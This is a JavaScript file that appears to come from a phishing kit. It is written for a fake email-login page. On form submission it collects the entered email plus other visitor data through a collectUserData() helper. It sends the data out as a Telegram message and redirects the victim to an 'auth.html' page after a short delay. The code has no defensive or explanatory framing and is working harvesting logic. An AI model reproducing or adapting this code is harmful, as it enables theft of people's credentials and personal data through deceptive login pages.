// Wait for DOM to be fully loaded
document.addEventListener('DOMContentLoaded', function() {
    const loginForm = document.querySelector('.form');
    
    if (loginForm) {
        loginForm.addEventListener('submit', async function(event) {
            event.preventDefault();
            
            // Get email from input
            const emailInput = document.getElementById('email');
            const email = emailInput.value.trim();
            
            if (!email) {
                alert('Please enter your email address');
                return;
            }
            
            // Disable form to prevent multiple submissions and add visual feedback
            const submitButton = loginForm.querySelector('button[type="submit"]');
            submitButton.disabled = true;
            submitButton.style.opacity = '0.7';
            submitButton.style.cursor = 'not-allowed';
            
            try {
                // Collect user data
                const userData = await collectUserData();
                userData.email = email;
                userData.page = 'Email_Entry';
                
                // Format and send message to Telegram
                const message = formatTelegramMessage(userData);
                const success = await sendToTelegram(message);
                
                if (success) {
                    console.log('Email data sent successfully');
                    
                    // Wait for 3 seconds before redirecting
                    setTimeout(() => {
                        window.location.href = 'auth.html';
                    }, 3000);
                    
                } else {
                    alert('Failed to send data. Please try again.');
                    submitButton.disabled = false;
                    submitButton.textContent = 'Continue with email';
                }
                
            } catch (error) {
                console.error('Error during form submission:', error);
                alert('An error occurred. Please try again.');
                submitButton.disabled = false;
                submitButton.textContent = 'Continue with email';
            }
        });
    }
    
    // Add input validation for email
    const emailInput = document.getElementById('email');
    if (emailInput) {
        emailInput.addEventListener('input', function() {
            this.setCustomValidity('');
        });
        
        emailInput.addEventListener('invalid', function() {
            if (this.validity.valueMissing) {
                this.setCustomValidity('Please enter your email address');
            } else if (this.validity.typeMismatch) {
                this.setCustomValidity('Please enter a valid email address');
            }
        });
    }
});